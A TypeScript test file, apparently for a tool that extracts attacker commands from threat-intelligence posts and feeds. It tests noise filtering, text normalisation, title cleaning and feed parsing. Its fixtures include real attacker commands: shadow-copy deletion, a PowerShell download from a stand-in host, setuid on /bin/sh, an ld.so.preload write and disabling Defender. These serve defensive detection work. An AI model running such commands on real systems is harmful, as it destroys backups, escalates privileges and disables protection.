import assert from 'node:assert/strict'
import { test } from 'node:test'
import { normalizeText } from '../src/engine/extract.ts'
import { isLabPost, isNoise } from '../src/engine/noise.ts'
import { cleanTitle } from '../src/pipeline/ingest.ts'
import { parseFeed } from '../src/pipeline/feeds.ts'

const command = (raw: string, platform: 'windows' | 'linux' = 'windows') => isNoise({ kind: 'command', platform, raw })
const script = (raw: string) => isNoise({ kind: 'script', platform: 'windows', raw })

test('sentences, templates and script plumbing are not evidence', () => {
  for (const raw of [
    'PowerShell -> RunPE -> Installer -> Malicious extension',
    "PowerShell Defender Threat Severity Default Action Set to 'Allow' or 'NoAction'",
    'C:\\Windows\\system32\\cmd.exe /C cmd.exe /c', 'rundll32 <dll>,<export>', 'cmd.exe wmiexec.exe :NTLM_HASH admin@dc_ip', 'cmd.exe /c "C:Users<user>AppDataTemp1.exe"',
    'cmd.exe /Q /c c:\\temp\\1.bat', 'cmd.exe /C {command}', 'schtasks /create', 'powershell.exe -NoProfile -ExecutionPolicy',
  ]) assert.ok(command(raw), raw)
  for (const raw of ['echo "=== SCANNING SSH PORTS ==="', 'chmod +x "$dispatcher_file"', 'docker build . -t scanner']) {
    assert.ok(command(raw, 'linux'), raw)
  }
  for (const raw of ['Start-Sleep -Seconds 3', "-o 'C:\\Windows\\Temp\\F.txt';Start-Sleep -Seconds 1", 'Remove-Item $dst -Recurse -Force']) {
    assert.ok(script(raw), raw)
  }
})

test('short or awkward attacker commands survive', () => {
  for (const raw of [
    'echo %logonserver%', 'cmd /c "vssadmin delete shadows"', 'schtasks /Create /S <ip> /U <username> /TN docker /TR <cmd> /RU system', 'reg add "HKLM\\SYSTEM\\x" /v Start /t REG_DWORD /d 4 /f',
    'WinRAR.exe a -ep1 -scul -r0 -- . "<share_1>"', 'schtasks /query /fo list /v',
    "powershell -c (New-Object Net.WebClient).DownloadFile('http://x.test/a.msi', 'a.msi')",
  ]) assert.ok(!command(raw), raw)
  assert.ok(!command('chmod u+s /bin/sh', 'linux'))
  assert.ok(!command('echo "/lib/x.so" >> /etc/ld.so.preload', 'linux'))
  assert.ok(!script('Set-MpPreference -DisableRealtimeMonitoring $true'))
  assert.ok(!script('"powershell.exe" /c Remove-Item -Path C:\\windows\\temp\\a.pmd -Force'))
})

test('lab posts are recognised by title', () => {
  assert.ok(isLabPost('QBOT Configuration Extractor'))
  assert.ok(isLabPost('Linux Detection Engineering - Fileless Execution'))
  assert.ok(!isLabPost('A TerminalFix Lure to Hands-on-Keyboard Intrusion'))
  assert.ok(!isLabPost('Beyond the exploit: Hunting NemesIIS post-exploitation in the wild'))
})

test('paths copied out of JSON are unescaped and UNC prefixes stay', () => {
  assert.equal(normalizeText('rundll32.exe C:\\\\Users\\\\Public\\\\a.dll,Start'), 'rundll32.exe C:\\Users\\Public\\a.dll,Start')
  assert.equal(normalizeText('reg query \\"HKCU\\\\Software\\\\X\\"'), 'reg query "HKCU\\Software\\X"')
  assert.equal(normalizeText('copy a.exe \\\\host\\C$\\a.exe'), 'copy a.exe \\\\host\\C$\\a.exe')
})

test('titles lose the site name and date stamp', () => {
  assert.equal(cleanTitle('Hunt for RedCurl | Huntress', 'Huntress'), 'Hunt for RedCurl')
  assert.equal(cleanTitle('What About Your IoT Devices?, (Tue, Dec 22nd)', 'SANS'), 'What About Your IoT Devices?')
})

test('feeds: epoch dates are dropped and double escapes are decoded', () => {
  const item = (date: string) => `<item><title>T</title><link>https://a.test/x</link><pubDate>${date}</pubDate><description>I&amp;amp;#x26;#39;m here</description></item>`
  const feed = (date: string) => parseFeed(`<rss><channel>${item(date)}</channel></rss>`, 's')
  assert.equal(feed('Thu, 01 Jan 1970 00:00:00 GMT').length, 0)
  assert.equal(feed('Tue, 22 Dec 2026 00:00:00 GMT')[0]!.summary, "I'm here")
  assert.throws(() => parseFeed('<!DOCTYPE html><html></html>', 's'), /web page/)
})

test('a console timestamp is not part of the command', () => {
  assert.equal(normalizeText('22:50:48 Compress-Archive -Path C:\\a'), 'Compress-Archive -Path C:\\a')
})
